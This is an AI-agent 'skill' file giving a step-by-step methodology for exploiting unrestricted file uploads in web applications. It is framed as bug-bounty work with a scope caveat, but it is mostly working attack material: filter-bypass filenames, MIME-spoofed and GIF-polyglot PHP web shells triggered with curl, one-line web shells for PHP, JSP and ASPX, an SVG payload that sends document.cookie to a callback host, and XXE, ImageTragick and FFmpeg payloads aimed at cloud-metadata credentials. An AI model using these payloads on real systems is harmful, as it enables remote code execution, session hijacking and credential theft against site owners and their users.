---
name: hunt-file-upload
description: 'Hunts unrestricted / unsafe file-upload vulnerabilities on web applications and
  APIs — any feature that accepts a file: avatars, profile pictures, attachments, document
  import, resume/CV upload, image processors, PDF/screenshot generators, and bulk importers.
  Covers extension-filter bypasses (double extension shell.jpg.php, case shell.pHp, alternate
  shell.php5/.phtml), Content-Type/MIME spoofing, magic-byte prefixing (GIF89a polyglots),
  null-byte and trailing-character tricks, path traversal in the filename (../../shell.php),
  SVG-to-stored-XSS, XXE inside Office/ZIP (DOCX/XLSX), Zip-Slip archive traversal, and
  ImageMagick/ImageTragick + FFmpeg media-processor SSRF — escalating an upload to an RCE web
  shell. Use when testing a file-upload parameter, hunting upload-to-RCE, planting a web shell,
  or turning an avatar upload into XSS. Activates for /upload /avatar /attachment /import
  endpoints, multipart/form-data file fields, content-type and magic-byte validation, webshell,
  and polyglot file payloads.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- file-upload
- unrestricted-upload
- web-application
- web-shell
- polyglot
- magic-bytes
- SVG-XSS
- path-traversal
- ImageTragick
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1505.003
- OWASP-A03
- OWASP-A04
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1505.003
- T1059
owasp:
- A04:2021-Insecure-Design
- A03:2021-Injection
related_skills:
- hunt-rce
- hunt-xss
- hunt-xxe
- hunt-ssrf
---
# Hunt: Unrestricted File Upload

## When to Use

Use this skill when the target exposes any feature that accepts a file from the user — image
uploads, document import, attachments, or media processing. An upload becomes a vulnerability
when the server stores the file in a web-reachable path **and** serves or executes it, or when
a downstream processor (image library, PDF renderer, archive extractor) parses attacker bytes.

Every avatar, profile-picture, attachment, resume, logo, banner, "import from file", and
report/PDF feature is a candidate. Value is highest when the stored file lands under the web
root and is served back from the application origin. Priority targets:

- Avatar / profile-picture uploads that serve the file back from the app domain (RCE or XSS)
- Document/spreadsheet import (CSV/DOCX/XLSX) — XXE and formula/template injection surfaces
- Server-side image or PDF processing (ImageMagick, FFmpeg, wkhtmltopdf) — SSRF / RCE
- Archive uploads that are extracted server-side (Zip-Slip path traversal)
- Any endpoint whose response confirms the stored path (you can then request the file directly)

**Authorization:** only test targets covered by an explicit, written engagement scope. Planting
a web shell or writing files outside the upload directory modifies the target — confirm the host
and the upload feature are in scope, and prefer the least-destructive proof (a benign marker
file or a `phpinfo()`/`id` one-liner you remove afterward) over a full interactive shell.

## Prerequisites

- A proxy (Burp/ZAP) to edit the multipart request — `Content-Type`, `filename`, and the body
  bytes are all independently tamperable.
- Knowledge of the server stack (PHP/ASP/JSP/Node) — it dictates which web-shell extension
  executes (`.php`/`.phtml`/`.php5`, `.asp`/`.aspx`, `.jsp`/`.jspx`).
- `curl` or `ffuf` for direct retrieval of the stored file and for fuzzing the upload path.
- An out-of-band (OOB) listener (`interactsh-client`, Burp Collaborator) for blind paths —
  XXE-in-DOCX, media-processor SSRF, and PDF SSRF all confirm out-of-band.
- `exiftool` / `hexdump` to craft and verify magic-byte prefixes and polyglots.

## The Execution Gate (read first — non-negotiable)

**A stored file is not a finding. Proven code execution, script execution, or out-of-band
fetch is.** This is the grounding discipline: an upload that lands on disk but is never
served, never executed, and never parsed unsafely is a configuration smell, not a vulnerability.

**NOT confirmation:**
- The upload returns `200 OK` / "upload successful" — that only means it was accepted.
- The file appears in a listing or you get a stored URL — storage ≠ execution.
- A `.php` upload that, when requested, **downloads or renders as text** — the server is not
  passing it to the interpreter.

**IS confirmation:**
- Requesting the uploaded file returns the **output** of your code (`id`, `whoami`,
  `phpinfo()`), not its source.
- An uploaded SVG/HTML served from the app origin **executes your script** in a victim context.
- A DOCX/XLSX or media file triggers an **OOB callback** (DNS/HTTP) you control, proving the
  server parsed your payload (XXE / ImageTragick / FFmpeg SSRF).

**Workflow:** upload → locate the stored path → request it directly → confirm execution/output
or an OOB hit. Claim RCE/XSS/SSRF only after that confirmation. No execution ⇒ downgrade to
"unrestricted upload (no proven execution)" and quantify what is actually reachable.

## Workflow

### Step 1 — Map every upload sink and learn the server's rules
Find each file input, then send a clean, valid file of the *expected* type and watch the
response. Capture: the stored filename (renamed? hashed?), the storage path/URL, and whether
the file is served from the app origin or a separate/sandboxed domain. Then probe the filter
by changing one variable at a time (extension, then `Content-Type`, then magic bytes) so you
learn exactly which check rejects you.

High-signal endpoints:
```
/upload  /avatar  /profile-picture  /attachment  /import  /file
/api/*/upload  /api/*/import  /api/*/avatar  /api/*/attachment
/generate-pdf  /export  /screenshot  /convert  /thumbnail
```

### Step 2 — Defeat the extension filter
Blocklist filters miss alternates; allowlist filters fall to double extensions and parser
quirks. Try, in order:
```
shell.phtml   shell.php5   shell.php7   shell.pht   shell.phar   # PHP alternates often unblocked
shell.pHp     shell.PHP                                          # case variation vs naive blocklist
shell.jpg.php                                                    # double extension (last wins)
shell.php.jpg                                                    # works where Apache picks first known handler
shell.php%00.jpg   shell.php\x00.jpg                             # null byte (legacy PHP/CGI truncation)
shell.php%20   shell.php.   shell.php:::$DATA                    # trailing space/dot/ADS (Windows/IIS)
shell.asp;.jpg   shell.aspx;1.jpg                                # IIS semicolon truncation
```
Also test the `.htaccess` trick on Apache: upload an `.htaccess` that maps a benign extension
to the PHP handler, then upload `shell.benign`:
```apache
AddType application/x-httpd-php .benign
```

### Step 3 — Defeat MIME / Content-Type validation
If the filter trusts the multipart `Content-Type` header, set it to an allowed type while the
filename/body stay malicious:
```http
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['c']); ?>
```

### Step 4 — Defeat magic-byte / content sniffing
If the server validates file *content* (e.g., `getimagesize()`), prepend a valid signature so
the bytes sniff as an image but the interpreter still runs the trailing code (polyglot):
```php
GIF89a;
<?php system($_GET['c']); ?>
```
Common signatures to prepend:

| Format | Hex signature | ASCII prefix |
|--------|---------------|--------------|
| GIF    | `47 49 46 38 39 61` | `GIF89a` |
| JPEG   | `FF D8 FF E0`       | (binary) |
| PNG    | `89 50 4E 47 0D 0A 1A 0A` | (binary) |
| ZIP/DOCX | `50 4B 03 04`     | `PK..` |

Build and verify the polyglot:
```bash
printf 'GIF89a;\n<?php system($_GET["c"]); ?>\n' > shell.php.gif
hexdump -C shell.php.gif | head -1   # confirm 47 49 46 38 39 61 leads
```

### Step 5 — Locate the file and trigger execution
Find the stored URL (response body, `Location` header, or predictable path), request it, and
pass your command:
```bash
curl "https://target.com/uploads/shell.php?c=id"
# expect: uid=33(www-data) gid=33(www-data) ...   ← RCE confirmed (Execution Gate satisfied)
```
If the path is renamed/hashed and not disclosed, fuzz likely locations before giving up:
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-files.txt \
  -u "https://target.com/uploads/FUZZ" -mc 200
```

### Step 6 — Path traversal in the filename
If the server preserves the client filename, escape the upload directory to drop the file
somewhere executable (or overwrite a sensitive file):
```
filename="../../../../var/www/html/shell.php"
filename="..%2f..%2f..%2fshell.php"          # URL-encoded slashes
filename="....//....//shell.php"             # nested traversal vs naive ../ stripping
```

### Step 7 — SVG / HTML → stored XSS
When script extensions are blocked but `image/svg+xml` (or HTML) is allowed and served inline
from the app origin, upload active markup. SVG is **not** sandboxed like a raster image:
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://YOUR.callback/c?'+document.cookie)</script>
</svg>
```
Confirm by opening the served file URL and observing your script run in the app origin (cookie/
DNS callback), not merely that the SVG renders.

### Step 8 — Parser-side payloads (XXE, ImageTragick, FFmpeg, Zip-Slip)
When the upload is *processed* server-side, the parser is the sink — these are usually blind,
so wire an OOB callback:
```bash
# XXE inside an Office/ZIP document (edit word/document.xml or [Content_Types].xml)
#   <!DOCTYPE x [<!ENTITY e SYSTEM "http://YOUR.callback/xxe">]> ... &e;

# ImageMagick / ImageTragick (CVE-2016-3714) — upload as exploit.mvg or exploit.svg
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'

# FFmpeg SSRF — upload an .m3u8/.avi referencing an internal URL as a segment
#   #EXTM3U
#   #EXT-X-MEDIA-SEQUENCE:0
#   #EXTINF:1.0
#   http://169.254.169.254/latest/meta-data/

# HTML→PDF (wkhtmltopdf/headless) SSRF — submit HTML that gets rendered to PDF
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>

# Zip-Slip — upload an archive whose entry name escapes the extraction dir
#   entry: ../../../../var/www/html/shell.php
```

## Payload / Bypass Reference

```
# Extension bypass     shell.phtml  shell.php5  shell.pHp  shell.jpg.php  shell.php%00.jpg  shell.php.  shell.asp;.jpg
# MIME spoof           filename="shell.php" + Content-Type: image/jpeg
# Magic-byte polyglot  GIF89a;\n<?php system($_GET['c']); ?>     (sniffs as GIF, runs as PHP)
# Apache .htaccess     AddType application/x-httpd-php .benign  then upload shell.benign
# Path traversal       ../../../var/www/html/shell.php   ..%2f..%2f   ....//....//
# SVG stored XSS       <svg xmlns=...><script>...</script></svg>
# Office XXE           malicious DTD inside word/document.xml of a DOCX (PK.. zip)
# ImageTragick MVG     fill 'url(http://169.254.169.254/...)'      (.mvg/.svg)
# FFmpeg SSRF          .m3u8 / .avi with internal URL as a segment reference
# Zip-Slip             archive entry "../../../path/shell.php"
```

Web shells by stack: PHP `<?php system($_GET['c']); ?>` · JSP
`<% Runtime.getRuntime().exec(request.getParameter("c")); %>` · ASPX
`<%@ Page Language="C#"%><% System.Diagnostics.Process.Start("cmd","/c "+Request["c"]); %>`.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show the *served* uploaded file returning command output,
   executing script in the app origin, or firing a confirmed OOB callback — not just that the
   upload succeeded. "The file was accepted" alone is insufficient.
2. **What does the victim lose?** RCE on the web server → full compromise? Stored XSS hitting
   every viewer? Internal credentials via parser SSRF? If the file is stored but never served
   or executed, severity is low — say so and quantify what is actually reachable.
3. **Reproducible in 10 minutes from scratch?** Upload endpoint still live, the stored path is
   still retrievable, the payload still executes (not a one-off race), and a second person can
   follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Double extension** | `shell.jpg.php` — passes a "contains an image extension" check while the last extension drives execution |
| **Magic bytes** | The leading signature bytes a content sniffer reads (`GIF89a`, `FF D8 FF`); a polyglot fakes them |
| **Polyglot** | One file valid as two types — sniffs as an image, executes as a script |
| **Web shell** | An uploaded script (`.php`/`.jsp`/`.aspx`) that runs attacker commands when requested |
| **Zip-Slip** | Archive entry with `../` traversal that extracts outside the intended directory |
| **ImageTragick** | ImageMagick delegate/MVG flaw (CVE-2016-3714) — image processing fetches URLs / runs commands |
| **Content sniffing** | Server validating a file by its bytes (`getimagesize()`) rather than its extension |

## Tools & Systems

- **Burp / ZAP** — edit the multipart request: filename, `Content-Type`, and body independently
- **curl** — retrieve the stored file and trigger the web shell
- **ffuf** — locate renamed/hashed uploads and fuzz the upload directory
- **exiftool / hexdump** — craft and verify magic-byte prefixes and polyglots
- **interactsh / Burp Collaborator** — OOB confirmation for blind XXE / media-processor SSRF
- **ImageMagick, FFmpeg, wkhtmltopdf** — the server-side processors that turn an upload into SSRF/RCE

## Common Pitfalls

- **Reporting "upload accepted" as the bug.** Acceptance ≠ execution. Always retrieve and
  trigger the file (see the Execution Gate).
- **Assuming `.php` always runs.** If the server returns it as text/download, the interpreter
  isn't mapped — pivot to `.phtml`/`.php5`, the `.htaccess` trick, or a different sink.
- **Forgetting the file may be sandboxed.** SVG/HTML XSS only matters when served *inline from
  the app origin* — a separate sandbox/CDN domain neutralizes it.
- **Skipping content sniffing.** A naive extension bypass fails against `getimagesize()`; you
  need the magic-byte polyglot, not just a renamed file.
- **Treating blind parser bugs as dead ends.** XXE-in-DOCX, ImageTragick, and FFmpeg SSRF show
  no reflected output — wire an OOB listener before concluding "no impact."
- **Leaving live web shells behind.** Remove any uploaded shell/marker at engagement end and
  note it in the report; an unauthenticated shell you forget is a real exposure.

## Related Skills & Chains

- **hunt-rce** — an executable upload *is* RCE; this skill is the most direct web-shell path
  and feeds the post-exploitation steps in hunt-rce.
- **hunt-xss** — blocked script extensions still yield stored XSS via SVG/HTML served from the
  app origin.
- **hunt-xxe** — Office/ZIP uploads (DOCX/XLSX) carry XML; a malicious DTD turns an "import"
  feature into blind OOB file exfiltration.
- **hunt-ssrf** — server-side image/PDF/media processors (ImageMagick, FFmpeg, wkhtmltopdf)
  fetch attacker URLs, reaching cloud metadata and internal services.
- Pairs with Hannibal's recon dorks that surface `/upload`, `/avatar`, and import endpoints;
  this skill confirms and weaponizes them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
